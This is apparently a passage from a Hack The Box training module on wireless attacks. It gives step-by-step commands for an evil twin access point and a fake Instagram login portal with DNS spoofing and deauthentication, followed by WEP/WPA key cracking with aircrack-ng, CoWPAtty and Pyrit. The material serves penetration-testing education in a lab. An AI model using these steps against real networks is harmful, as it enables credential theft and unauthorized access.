wirespy » Select the wireless interface to use:
1) wlan0:  02:00:00:00:02:00
2) wlan1:  02:00:00:00:03:00
3) quit
wirespy » 1

BSSID              SSID              Channel    Frequency Signal (dBm)   Signal (%)    WPS    WPA   WPA2    WEP   TKIP
52:CD:8C:79:AD:87  HTB-Wireless            1         2412       -30.00      116.667                  YES           YES

```

We can also use `status` to see if we are currently running an evil twin, honeypot, or packet capture.

```shell
wirespy » status

    eviltwin       > not running
    honeypot       > not running
    packet capture > not running

```

---

## Performing the Evil Twin Attack


Now, return to the WireSpy interactive shell. From here, we will initiate the Evil Twin attack by entering the `eviltwin` command.

```shell
wirespy » eviltwin
```

When prompted to select the internet-facing interface, choose `wlan1`. This interface is used to provide internet access to victims connected to the Evil Twin. 

Subsequently, we will be asked about MAC address randomization. Select `no` to avoid potential instability.

```shell
wirespy » Select the Internet-facing interface:
Device "eth0@if10" does not exist.
Device "eth0@if10" does not exist.
1) eth0@if10:  
2) wlan0mon:
3) wlan1: 
4) quit
wirespy > eviltwin » 3
wirespy » Do you wish to randomise wlan1 MAC address (this option can cause problems)?
1) yes
2) no
3) quit
wirespy > eviltwin » 2
```

Next, select the wireless interface to use for scanning and deauthentication. In this case, select `wlan0mon`. When prompted, choose `yes` to randomize its MAC address (this is generally recommended for privacy and evasion).

```shell
wirespy » Select the wireless interface to use:
1) wlan0mon:  f0:58:49:05:98:0b
2) wlan1:  00:09:fb:78:2a:44
3) quit
wirespy > eviltwin » 1
rfkill: cannot open /dev/rfkill: No such file or directory
wirespy > informat » Starting monitor mode on wlan0mon...
wirespy » Do you wish to randomise wlan0mon MAC address (this option is recommended)?
1) yes
2) no
3) quit
wirespy > eviltwin » 1
wirespy > informat » Randomising wlan0mon MAC address...
Current MAC:   02:00:00:00:02:00 (unknown)
Permanent MAC: 02:00:00:00:02:00 (unknown)
New MAC:       00:40:71:d0:cd:0e (ATM COMPUTER GMBH)
```

After interface selection, WireSpy will automatically terminate any background processes that may interfere with the attack. It will then scan for nearby access points, display them for selection, and show a brief explanation of the Evil Twin attack.

```shell
wirespy > informat » Killing processes that may interfere with the honeypot|eviltwin...
 

BSSID              SSID              Channel    Frequency Signal (dBm)   Signal (%)    WPS    WPA   WPA2    WEP   TKIP
52:CD:8C:79:AD:87  HTB-Wireless            1         2412       -30.00      116.667                  YES           YES

This attack consists of creating an evil copy of an access point and repeatedly sending deauth packets to its clients to force them to connect to our evil copy. Consequently, choose the same ESSID, BSSID and wireless channel as the targeted access point.
To properly perform this attack the attacker should first scan all the in-range access points to select a target. Next step is to copy the BSSID, ESSID and channel of the selected target access point, to create its twin. 
The final step is to deauthenticate all the clients from the target access point, so that the victims may connect to the evil twin.
```

Once the target is identified, enter the exact `ESSID`, `BSSID`, and `wireless channel` of the access point you wish to spoof.

```shell
wirespy > eviltwin » Enter the eviltwin ESSID (the value must be identical to the legitimate access-point to spoof):
wirespy » HTB-Wireless
wirespy > eviltwin » Enter the eviltwin BSSID (the value must be identical to the legitimate access-point to spoof):
wirespy » 52:CD:8C:79:AD:87
wirespy > eviltwin » Enter the wireless channel to use (the value must be identical to the legitimate access-point to spoof):
wirespy » 1
```

Wirespy will then perform a `deauthentication attack` against the legitimate AP. 

![Terminal windows showing deauthentication packets sent to HTB-Wireless clients and an Evil Twin access point waiting for connections, with setup instructions in the background.](images/module-298-073.png)

Following the deauthentication phase, `WireSpy` proceeds with the network setup: enabling IP forwarding, configuring NAT rules, resetting any previous DHCP leases, and launching the DHCP service to provide internet access to connected victims.

```shell
wirespy > informat » Enabling IP forwarding...
wirespy > informat » Configuring NAT iptables...
wirespy > informat » Resetting pre-existing DHCP leases...
wirespy > informat » Backing up /etc/dhcp/dhcpd.conf, /etc/default/isc-dhcp-server and importing the new configurations...
wirespy > informat » Starting DHCP server to provide the victims with internet access...
Starting isc-dhcp-server (via systemctl): isc-dhcp-server.service.
wirespy > informat » The eviltwin HTB-Wireless is now running...
```

Finally, we enter `start capture` to monitor and log victim activity.

```shell
wirespy » start capture
wirespy > informat » Packet capture started, the resulting file will be ./logs/capture_20250918-003638.pcap
```

Once a client associates with the rogue access point, an attacker gains a Man-in-the-Middle (MiTM) position, effectively routing all the victim's traffic through the rogue AP's gateway. This allows the attacker to intercept, monitor, and manipulate network traffic, posing significant risks to the victim's data privacy and security.

With an attacker having MITM position, several attacks become available:

- `Phishing Pages`: Redirect the client to a phishing page that mimics the legitimate login portal. This can trick users into entering their credentials, which we can then capture.
- `Fake Captive Portal`: Set up a fake captive portal that requests login credentials, often used in public Wi-Fi networks, to capture usernames and passwords.
- `SSL Stripping`: Downgrade HTTPS connections to HTTP, allowing us to intercept and read unencrypted data sent by the client.
- `Packet Sniffing`: Capture and analyze all traffic between the client and the internet, extracting sensitive information such as session cookies, passwords, and personal data.
- `DNS Spoofing`: Redirect the client's DNS requests to a malicious server, leading them to fake websites where further attacks can be executed.

---

## Moving On

In the next sections, we will demonstrate several of these MITM attack techniques using Wifipumpkin3. We will showcase how to build a custom captive portal with CaptiveFlask, and how to perform DNS spoofing to redirect victims into the phishing workflow.


# WiFiPumpkin3

---

[WiFiPumpkin3](https://github.com/P0cL4bs/wifipumpkin3) is a Python-based, open-source framework used to create rogue Wi-Fi access points and simulate adversarial network environments. It's popular tool among penetration testers and red teamers for conducting man-in-the-middle (MITM) attacks, deploying phishing portals, and analyzing user behavior.

Available in both a free community edition and a commercial Pro edition, WiFiPumpkin3 offers additional capabilities in its Pro version, including phishing templates, a web-based dashboard, and expanded traffic analysis tools.

Previously, in the [Wi‑Fi Evil Twin Attacks](https://academy.hackthebox.com/module/291/section/3284) module, we explored techniques like the [Microsoft365 Captive Portal Login Attack](https://docs.wifipumpkin3.com/blog/tutorials/phishkin3) and [DNS Spoofing](https://en.wikipedia.org/wiki/DNS_spoofing) using WiFiPumpkin3. In this section, we'll focus on creating and installing a custom `CaptiveFlask` plugin that deploys a fake captive portal using an Instagram-style login page, with the goal of capturing user credentials.

---

## Creating a Custom Captive Portal with CaptiveFlask

To demonstrate this, we'll repurpose a public Instagram login template for use in WiFiPumpkin3. Before starting, make sure you have:

- A text editor such as `vim`, `nano`, or `mousepad`
- A login page template built with `HTML`,`CSS`, and `JavaScript`

Start by cloning the template from GitHub.

```shell
git clone https://github.com/trananhtuat/instagram-login.git
```

Next, adapt the template to meet CaptiveFlask requirements, as laid out in the official [documentation](https://docs.wifipumpkin3.com/blog/tutorials/captiveflask).


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> The documentation can be difficult to follow. To save time, the lab VM already contains a pre-built version of the template at <code>/opt/instagram</code>.
</div>
<br>

Once your HTML/CSS/JS are ready, create a Python file (e.g., `instagram.py`) in the same directory to define the plugin metadata and paths.

```shell
cat <<EOF > instagram.py
from wifipumpkin3.plugins.captiveflask.plugin import CaptiveTemplatePlugin
import wifipumpkin3.core.utility.constants as C

class Instagram(CaptiveTemplatePlugin):
    Name = "instagram"
    Version = "1.0"
    Description = "Template for instagram page login"
    Author = "YourName"
    TemplatePath = C.TEMPLATES_FLASK + "templates/instagram"
    StaticPath = C.TEMPLATES_FLASK + "templates/instagram/static"
    Preview = C.TEMPLATES_FLASK + "templates/instagram/preview.png"
EOF
```

Now, compress the folder and plugin script into a ZIP archive.

```shell
zip -r instagram.zip instagram instagram.py 

adding: instagram/ (stored 0%)
  adding: instagram/static/ (stored 0%)
  adding: instagram/static/css/ (stored 0%)
  adding: instagram/static/css/app.css (deflated 77%)
  adding: instagram/static/js/ (stored 0%)
  adding: instagram/static/js/app.js (deflated 67%)
  adding: instagram/static/images/ (stored 0%)
  adding: instagram/static/images/slide(5).jpg (deflated 1%)
  adding: instagram/static/images/slide(4).jpg (deflated 1%)
  adding: instagram/static/images/slide(1).jpg (deflated 2%)
  adding: instagram/static/images/app-store.png (deflated 0%)
  adding: instagram/static/images/logo-dark.png (deflated 13%)
  adding: instagram/static/images/gg-play.png (deflated 3%)
  adding: instagram/static/images/slide(2).jpg (deflated 2%)
  adding: instagram/static/images/phone-frame.png (deflated 0%)
  adding: instagram/static/images/facebook-icon.png (deflated 34%)
  adding: instagram/static/images/favicon.png (deflated 0%)
  adding: instagram/static/images/logo-light.png (deflated 3%)
  adding: instagram/static/images/slide(3).jpg (deflated 1%)
  adding: instagram/templates/ (stored 0%)
  adding: instagram/templates/login_successful.html (stored 0%)
  adding: instagram/templates/login.html (deflated 77%)
  adding: instagram.py (deflated 51%)
```

This archive can now be imported into WiFiPumpkin3.

---

## Installing CaptiveFlask Plugin Template

With your `instagram.zip` file ready, launch WiFiPumpkin3 with elevated privileges. You can use either `wp3` or `wifipumpkin3`.

```shell
sudo wp3

     ___ _____     ___                  __    _      ____
 | | /| / (_) __(_)___/ _ \__ ____ _  ___  / /__ (_)__  |_  /
 | |/ |/ / / _// /___/ ___/ // /  ' \/ _ \/  '_// / _ \_/_ < 
 |__/|__/_/_/ /_/   /_/   \_,_/_/_/_/ .__/_/\_\/_/_//_/____/ 
                                   /_/                       
                                            codename: Gao
by: @mh4x0f - P0cL4bs Team | version: 1.1.7 main
[*] Session id: 59aa969c-b13e-11f0-bb63-d6e5dce99f55 
wp3 >
```

Next, we need to select the appropriate module. To view available modules, use the `show` command.

```shell
wp3 > show

[*] Available Modules:
======================

 Name                     | Description
--------------------------+-----------------------------------------------------
 misc.custom_captiveflask | Install custom captiveflask templates
 misc.extra_captiveflask  | Extra customs captiveflask templates
 spoof.dns_spoof          | Perform a dns spoof with accesspoint attack
 wifi.wifideauth          | Sends deauthentication packets to a wifi network AP
 wifi.wifiscan            | Scan WiFi networks and detect devices
```


To install the custom CaptiveFlask template, we can use the `misc.custom_captiveflask` module.

```shell
wp3 > use misc.custom_captiveflask
```

Now let's check what commands are available within this module by typing `help`.


```shell
wp3 : custom_captiveflask > help

[*] Available Commands:
=======================

    Commands	 Description
    --------	 -----------
    back      	go back one level
    help      	show this help
    install   	install captiveflask template by zip file
```

We can see that the `install` command is used to add new CaptiveFlask templates. To view its full usage, run `?install`.

```shell
wp3 : custom_captiveflask > ?install
install new template on captiveflask:
 
 Usage: install plugin_name file_complete_path.zip
 param plugin_name: the plugin_name name is the same [plugin_name].py
 file_complete_path.zip: complete file path with .zip 

 Description:
    Install a custom captiveflask templates from command line
    require restart the wifipumpkin3 for load all plugins


Referencies:
   https://wifipumpkin3.github.io/docs/getting-started#creating-captive-portal-template
```

Now that we know the syntax, let's install the plugin we created.
 
```shell
wp3 : custom_captiveflask > install instagram /opt/instagram.zip
[*] copy content file .zip to /tmp/instagram.zip
[*] extracted files on : /tmp/instagram.py
[*] copy content file to /usr/local/lib/python3.10/dist-packages/wifipumpkin3/plugins/captiveflask/instagram.py
[*] plugin instagram install sucessful
```

Once the plugin is installed successfully, you can exit WiFiPumpkin3.

```shell
wp3 : custom_captiveflask > back
wp3 > exit
```

---

## Performing the Captive Portal Attack

Let's begin by enabling monitor mode and scanning for potential target access points.

```shell
sudo airmon-ng start wlan0
sudo airodump-ng wlan0mon -c 1

 CH  1 ][ Elapsed: 24 s ][ 2025-10-29 02:00 ][ Are you sure you want to quit? Press Q again to quit.

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 52:CD:8C:79:AD:87  -28 100      248        6    0   1   54   WPA2 TKIP   PSK  HTB-Wireless

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 52:CD:8C:79:AD:87  22:29:92:8F:87:75  -29   54 -54      0        6
```

Based on the output, we identify our target network as `HTB-Wireless`. Next, we will use Wifipumpkin3 to create a rogue access point with the same name, allowing us to intercept connections and perform the attack.

```shell
sudo wp3

                            .,'
                        .''.'
                        .' .'
            .    ' . ~,'  `.~ . `    .
        . '  .  '   .`:_. . _:'.   `  .  ` .
    .'   .'     ,     .'^'.    .     `.   `.
    .    .       .A.  .     . .A.       .    .
                .d000b.      .d000b.
    '    '    .d0000000b.  .d0000000b.    `    `
    .    .      .      . db  .     .      .    .
                        d00b
    `    `?0o.  `     `     '    '  .o0P'    '
        .    `?00   ooooo.  .ooooo   00P' .   .
        ` .   `?00000P ?0bd0P ?00000P' .' . '
            . . `~~   ~~~~  .~~'  . .
                ~     - ~~ -    ~
                                  codename: Gao
by: @mh4x0f - P0cL4bs Team | version: 1.1.7 main
[*] Session id: 985e9900-b144-11f0-9d2e-9ec5264f41f1 
wp3 >
```

After starting Wifipumpkin3, we configure the rogue access point running the following commands:

```shell
wp3 > set interface wlan1
wp3 > set channel 1
wp3 > set ssid HTB-Wireless
wp3 > ignore pydns_server
```

These commands set the wireless interface `wlan1` to host the access point, set the channel to `1`, assign the SSID to `HTB-Wireless` and exclude the `pydns_server` since the attack focuses on DNS spoofing.

To serve our custom portal, we'll configure the proxy settings next. Running the `proxies` command lists the available proxies. We'll set `captiveflask` as the active proxy.

```shell
wp3 > proxies

[*] Available proxies:
======================

 Proxy        | Active   |   Port | Description
--------------+----------+--------+-------------------------------------------------------
 noproxy      | True    |     80 | Runnning without proxy redirect traffic
 evilqr3      | False    |     80 | Proxy for create captive portal QR phishing WhatsA...
 phishkin3    | False    |     80 | Proxy for create captive portal with external phis...
 captiveflask | False    |     80 | Allow block Internet access for users until they o...
 pumpkinproxy | False    |   8080 | Transparent proxies that you can use to intercept ...
 
wp3 > set proxy captiveflask
```

Let's run `proxies` again and confirm that the `instagram` captive portal template is available.

```shell
wp3 > proxies

<SNIP>

[*] Captive Portal plugins:
===========================

 Name      | Active
-----------+----------
 DarkLogin | True
 FlaskDemo | False
 Login_v4  | False
 instagram | False
 loginPage | False


[*] Settings:
=============

 force_redirect_https_connection=false
 force_redirect_sucessful_template=true
 force_redirect_to_url=
 proxy_port=80


help settings
=============
 
 Usage: set [proxy_name].[settings] [value]

 param [proxy_name]: The proxy name
 param [settings]: The settings optiion name
 param [value]: The value name (true or false or string_path)

 Description:
    set setttings variable for especific proxy 

Referencies:
   https://wifipumpkin3.github.io/docs/getting-started#core-commands
```

Next, we'll set `captiveflask.instagram` to `true` to activate it.

```shell
wp3 > set captiveflask.instagram true
```

Next, we can run the `ap` command to view the current settings configured for our rogue AP, including the BSSID, SSID, channel, interface, interface_net, status, security and hostapd_config.

```shell
wp3 > ap

[*] Settings AccessPoint:
=========================

 bssid             | ssid         |   channel | interface   | interface_net   | status      | security   | hostapd_config
-------------------+--------------+-----------+-------------+-----------------+-------------+------------+------------------
 BC:F6:85:03:36:5B | HTB-Wireless |         1 | wlan1       | default         | not Running | false      | false
```

Next, let's review our DHCP configuration with `dhcpconf`. This tells us what IP range will be assigned to clients who connect.

```shell
wp3 > dhcpconf

[*] DHCP Server Option:
=======================

   Id | Class   | IP address range            | Netmask       | Router
------+---------+-----------------------------+---------------+-------------
    0 | A       | 10.0.0.20/10.0.0.50         | 255.0.0.0     | 10.0.0.1
    1 | B       | 172.16.0.100/172.16.0.150   | 255.240.0.0   | 172.16.0.1
    2 | C       | 192.168.0.100/192.168.0.150 | 255.255.255.0 | 192.168.0.1

[*] DHCP Server Settings:
=========================

 broadcast=10.0.0.255
 classtype=A
 leasetimeDef=600
 leasetimeMax=7200
 netmask=255.0.0.0
 range=10.0.0.20/10.0.0.50
 router=10.0.0.1
 subnet=10.0.0.0
```

We'll also want to enable DNS spoofing. Let's use the `spoof.dns_spoof` module to redirect traffic for specific domains.

```shells
wp3 > use spoof.dns_spoof
wp3 : dns_spoof > options

[*] Available Options:
======================

 Option     | Value    | Description
------------+----------+----------------------------------
 redirectTo | 10.0.0.1 | ip address to redirect traffic
 domains    |          | the targets domain's name server


wp3 : dns_spoof > set domains instagram.com
wp3 : dns_spoof > start

[*] DnsSpoof attack
===================

[*] Redirect to: 10.0.0.1 

[*] Targets:
============

[*] -> [instagram.com]

wp3 : dns_spoof > back
[*] module: dns_spoof running in background
[*] use jobs command displays the status of jobs started
```

After setting up the DNS spoofing configuration, we run the `start` command to start the rogue access point and initiate the attack:

```shell
wp3 > start

[+] enable forwarding in iptables...
[*] sharing internet connection with NAT...
[*] setting interface for sharing internet: eth0 
[*] settings for captive portal:
[*] allow FORWARD UDP DNS
[*] allow traffic to captive portal
[*] block all other traffic in access point
[*] redirecting HTTP traffic to captive portal
[+] starting hostpad pid: [2681]
wp3 > [+] hostapd is running
[*] starting pydhcp_server
[*] starting pydns_server port: 53
[+] starting captiveflask pid: [2687]
[*] starting sniffkin3 port: [80, 8080]
[+] sniffkin3 -> kerberos   activated
[+] sniffkin3 -> httpCap    activated
[+] sniffkin3 -> ftp        activated
[+] sniffkin3 -> emails     activated
[+] sniffkin3 -> hexdump    activated

 [  captiveflask  ] 01:48:43  - WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on http://10.0.0.1:80
```

Now, we can browse to the captive portal to verify that it's working.

![Instagram login page with username and password fields, Facebook login option, and mobile app download links. The URL and "Not secure" warning indicate this is a fake login page.](images/module-298-074.png)

To force the client to reconnect, let's deauthenticate them from the real access point.

```shell
sudo iwconfig wlan0mon channel 1
sudo aireplay-ng -0 10 -a 52:cd:8c:79:ad:87 -c 22:29:92:8F:87:75 wlan0mon

02:07:44  Waiting for beacon frame (BSSID: 52:CD:8C:79:AD:87) on channel 1
02:07:44  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:45  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:46  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:46  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:47  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:47  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:48  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:48  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:49  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
02:07:50  Sending 64 directed DeAuth (code 7). STMAC: [22:29:92:8F:87:75] [ 0| 0 ACKs]
```

When a user signs in to the captive portal, their credentials will be captured. 

![Terminal showing CaptiveFlask credentials: IP 10.0.0.1, login test@test.com, password testpassword.](images/module-298-075.png)

The Instagram login page template shown here is just one example. A broader, community-maintained collection of CaptiveFlask templates, including portals for Facebook, Google, Microsoft, Sophos, and others, can be found in this [repository](https://github.com/mh4x0f/extra-captiveflask). We encourage you to experiment with different templates and gain familiarity with their layouts and behaviors.

---

## Next Steps

In the previous sections, we explored a range of tools for performing Evil Twin and captive portal attacks. Now that you have a strong foundation for simulating rogue access points and credential harvesting, we will shift our focus to password cracking using tools like `aircrack-ng`, `Pyrit`, `cowpatty`, and `pmkidcracker`.

---


# Aircrack-ng

---

[Aircrack-ng](https://www.aircrack-ng.org/) is a well-known suite of tools used for auditing wireless networks. By now, we've likely interacted with it in several contexts. Although "Aircrack-ng" refers to the entire framework, it also names a specific binary within the suite that performs key recovery attacks. The `aircrack-ng` binary allows us to carry out offline dictionary and statistical attacks on captured handshakes or data packets in order to recover pre-shared keys. In this section, we’ll walk through some straightforward examples that can serve as a practical reference.

#### Benchmarking

Before starting a cracking session, it's helpful to assess our system's performance.

```shell
aircrack-ng -S

1628.101 k/s
```

This result tells us the CPU is testing around 1,628 passwords per second. Since Aircrack-ng is CPU-bound, running other heavy processes at the same time can significantly affect performance.

---

## 1. Cracking WEP

Once we've captured a sufficient number of packets containing IVs (initialization vectors), we can attempt to recover the WEP key. These IVs are typically collected during an ARP replay or similar packet injection attack. Currently, there are two main methods for cracking WEP: `PTW` and `Korek`.

#### PTW Method

The [PTW attack](https://web.archive.org/web/20070714194826/http://www.cdc.informatik.tu-darmstadt.de/aircrack-ptw/) (named after its authors Pyshkin, Tews, and Weinmann) is a statistical WEP cracking method. It is more efficient and requires far fewer IVs to recover the key.

```shell
aircrack-ng -b D2:13:94:21:7F:1A HTB.ivs

Reading packets, please wait...
Opening HTB.ivs
Read 567298 packets.

1 potential targets                                     Got 566693 out of 50000 IVs
Starting PTW attack with 566693 IVs...

                         KEY FOUND! [ EB:C8:7F:3A:03:D0:AF:DA:F6:8D:A5:E2:C7 ] 

Attack decrypted correctly: 100% captured IVs.
```


#### Korek Method

The Korek attack is a collection of older, brute-force-based techniques that rely on statistical biases in RC4. This method typically requires significantly more IVs to succeed.

```shell
aircrack-ng -K HTB.ivs 

Reading packets, please wait...
Opening HTB.ivs
Read 567298 packets.

   #  BSSID              ESSID                     Encryption

   1  D2:13:94:21:7F:1A                            WEP (0 IVs)

Choosing first network as target.

Reading packets, please wait...
Opening HTB.ivs
Read 567298 packets.

1 potential targets

                                             Aircrack-ng 1.6 


                               [00:00:17] Tested 1741 keys (got 566693 IVs)

   KB    depth   byte(vote)
    0    0/  1   EB(  50) 11(  20) 71(  20) 0D(  12) 10(  12) 68(  12) 84(  12) 0A(   9) 
    1    1/  2   C8(  31) BD(  18) F8(  17) E6(  16) 35(  15) 7A(  13) 7F(  13) 81(  13) 
    2    0/  3   7F(  31) 74(  24) 54(  17) 1C(  13) 73(  13) 86(  12) 1B(  10) BF(  10) 
    3    0/  1   3A( 148) EC(  20) EB(  16) FB(  13) 81(  12) D7(  12) ED(  12) F0(  12) 
    4    0/  1   03( 140) 90(  31) 4A(  15) 8F(  14) E9(  13) AD(  12) 86(  10) DB(  10) 
    5    0/  1   D0(  69) 04(  27) 60(  24) C8(  24) 26(  20) A1(  20) A0(  18) 4F(  17) 
    6    0/  1   AF( 124) D4(  29) C8(  20) EE(  18) 3F(  12) 54(  12) 3C(  11) 90(  11) 
    7    0/  1   DA( 168) 90(  24) 72(  22) F5(  21) 11(  20) F1(  20) 86(  17) FB(  16) 
    8    0/  1   F6( 157) EE(  24) 66(  20) DA(  18) E0(  18) EA(  18) 82(  17) 11(  16) 
    9    1/  2   7B(  44) E2(  30) 11(  27) DE(  23) A4(  20) 66(  19) E9(  18) 64(  17) 
   10    1/  1   01(   0) 02(   0) 03(   0) 04(   0) 05(   0) 06(   0) 07(   0) 08(   0) 

             KEY FOUND! [ EB:C8:7F:3A:03:D0:AF:DA:F6:8D:A5:E2:C7 ] 
	Decrypted correctly: 100%
```

The found key will be displayed as a series of hexadecimal bytes.

---

## 2. Cracking WPA/WPA2-PSK (4-Way Handshake)

To recover a WPA or WPA2 key, we first need to capture a valid 4-way handshake. With that in hand, we can launch a dictionary attack using a supplied wordlist.

```shell
aircrack-ng -w /opt/wordlist.txt HTB.pcap

Reading packets, please wait...
Opening HTB.pcap
Read 1093 packets.

   #  BSSID              ESSID                     Encryption

   1  2D:0C:51:12:B2:33  HTB-Wireless              WPA (1 handshake, with PMKID)
   2  DA:28:A7:B7:30:84                            Unknown
   3  53:68:F7:B7:51:B9                            Unknown
   4  95:D1:46:23:5A:DD                            Unknown



Index number of target network ? 1

Reading packets, please wait...
Opening HTB.pcap
Read 1093 packets.

1 potential targets

                               Aircrack-ng 1.6 

      [00:00:00] 802/14344392 keys tested (2345.32 k/s) 

      Time left: 1 hour, 41 minutes, 55 seconds                  0.01%

                           KEY FOUND! [ HTB@123 ]


      Master Key     : A2 88 FC F0 CA AA CD A9 A9 F5 86 33 FF 35 E8 99 
                       2A 01 D9 C1 0B A5 E0 2E FD F8 CB 5D 73 0C E7 BC 

      Transient Key  : 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 

      EAPOL HMAC     : A4 62 A7 02 9A D5 BA 30 B6 AF 0D F3 91 98 8E 45 
```

## 3. Managing Sessions

Cracking large wordlists can take hours, and unexpected shutdowns or suspensions may interrupt our progress. To avoid losing work, Aircrack-ng supports session management. By default, it saves session state every 10 minutes, including all options, input files, and wordlists. Session support works with both WEP and WPA cracking, and allows us to use multiple wordlists at once.

```shell
aircrack-ng --new-session current.session -w /opt/wordlist.txt,/usr/share/wordlists/rockyou.txt HTB.cap 
```

To resume where we left off, we can restore the saved session.

```shell
aircrack-ng --restore-session current.session
```

Progress will continue to be saved in 10-minute intervals as long as the session is active.

---


# CoWPAtty

---

[CoWPAtty](https://github.com/joswr1ght/cowpatty) is a lightweight WPA/WPA2-PSK cracking tool that performs dictionary attacks against captured 4-way handshakes. It simplifies the process of verifying handshake integrity and testing passphrases from a wordlist. Although it lacks GPU acceleration and is slower than more modern tools, CoWPAtty can be optimized with a table of precomputed PMK (Pairwise Master Key) hashes, commonly referred to as `Rainbow Tables`. These hashes are generated using the companion tool [genpmk](https://github.com/joswr1ght/cowpatty/blob/master/genpmk.1).

We'll begin by reviewing the available options and getting a sense of CoWPAtty's basic functionality.

```shell
cowpatty -h

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Usage: cowpatty [options]

	-f 	Dictionary file
	-d 	Hash file (genpmk)
	-r 	Packet capture file
	-s 	Network SSID (enclose in quotes if SSID includes spaces)
	-c 	Check for valid 4-way frames, does not crack
	-h 	Print this help information and exit
	-v 	Print verbose information (more -v for more verbosity)
	-V 	Print program version and exit
```

Next, we'll check if our capture contains a valid handshake before we move on to cracking.

---

## Verifying the Handshake

Before we attempt to crack the key, it's important to confirm that a valid handshake was captured. We'll use the `-c` flag to check the capture file, along with `-r` to specify its path.

```shell
cowpatty -c -r WPA-01.cap

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
```

If the handshake is valid, we can proceed to the cracking phase by providing a wordlist and specifying the network's SSID.

---

## Cracking the MIC (4-Way Handshake)

To begin the cracking prcoess, we'll use the `-r` option for the capture file, `-f` for the wordlist, and `-s` for the SSID.

```shell
cowpatty -r WPA-01.cap -f /opt/wordlist.txt -s HackTheBox

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
Starting dictionary attack.  Please be patient.

The PSK is "grasshopper".

18 passphrases tested in 0.06 seconds:  284.77 passphrases/second
```

With a working handshake and wordlist in place, we can explore how to improve performance using precomputed hashes.

---

## Generating the Rainbow Table

One way to accelerate WPA/WPA2 cracking is by using a table of precomputed [PMK (Pairwise Master Key)](https://networklessons.com/wireless/wpa-key-hierarchy-explained#Pairwise_Master_Key_PMK) hashes. These hashes are specific to a given SSID and are generated with the `genpmk` utility. We provide it with a wordlist, the target SSID, and the output path for the hashtable file.

```shell
genpmk -f /opt/rockyou.txt -d /tmp/hashtable -s HackTheBox

genpmk 1.3 - WPA-PSK precomputation attack. <jwright@hasborg.com>
File /tmp/hashtable does not exist, creating.
key no. 1000: skittles1
key no. 2000: preston1
key no. 3000: shadow13
key no. 4000: 0102030405
key no. 5000: grasshopper
key no. 6000: MAHALKITA
```

After generating the hash table, we can instruct CoWPAtty to use it with the `-d` option. 

```shell
cowpatty -d /tmp/hashtable -r WPA-01.cap -s HackTheBox

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
Starting dictionary attack.  Please be patient.

The PSK is "grasshopper".
```

In this case, using the hashtable allowed CoWPAtty to skip the [key derivation](https://en.wikipedia.org/wiki/Key_derivation_function) entirely, resulting in a faster crack.

---


# Pyrit

---

[Pyrit](https://github.com/JPaulMora/Pyrit) is a tool designed for accelerated offline password cracking against WPA/WPA2-PSK networks. It works by precomputing and storing `PMKs (Pairwise Master Keys)` derived from password candidates and access point SSIDs, allowing for faster cracking using a [space-time tradeoff](https://en.wikipedia.org/wiki/Space%E2%80%93time_tradeoff). This method is most effective in large-scale attacks, where time and efficiency matter. Pyrit was among the first tools to harness multi-core CPUs, GPUs, and clustered environments to parallelize the WPA key cracking process.

While the original project remains based on Python 2 and is no longer actively maintained, a Python 3 rewrite is in development. Despite its age, Pyrit remains a strong example of how to leverage hardware resources for WPA key recovery.

---

## Installing Pyrit

Begin by downloading the latest [official release](https://github.com/JPaulMora/Pyrit/archive/refs/tags/v0.5.0.zip) of Pyrit. This will fetch a ZIP archive of the source code from the project's GitHub repository and extract it to a working directory.

```shell
wget https://github.com/JPaulMora/Pyrit/archive/refs/tags/v0.5.0.zip -O Pyrit-v0.5.0.zip
unzip Pyrit-v0.5.0.zip
cd Pyrit-0.5.0
```

Next, we compile and install Pyrit from source. The `clean` step ensures no previous build artifacts remain, while `build` compiles the package. The `install --user` command installs it to the local user directory (i.e., no sudo required).

```shell
python2 setup.py clean
python2 setup.py build
python2 setup.py install --user
```

To make sure the `pyrit` command is recognized, add the local binary directory to your system's `PATH` variable. This change is appended to the `~/.bashrc` file, and then reloaded into the current shell session.

```shell
echo -e '\nexport PATH="$HOME/.local/bin:$PATH"' >> ~/.bashrc
source ~/.bashrc
```

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i>Note: Pyrit is pre-installed in the lab environment, so no additional setup or installation is required before executing the command.
</div>


Once installed, we can launch Pyrit to view its available options commands.

```shell
pyrit -h

Usage: pyrit [options] command

Recognized options:
  -b               : Filters AccessPoint by BSSID
  -e               : Filters AccessPoint by ESSID
  -h               : Print help for a certain command
  -i               : Filename for input ('-' is stdin)
  -o               : Filename for output ('-' is stdout)
  -r               : Packet capture source in pcap-format
  -u               : URL of the storage-system to use
  --all-handshakes : Use all handshakes instead of the best one
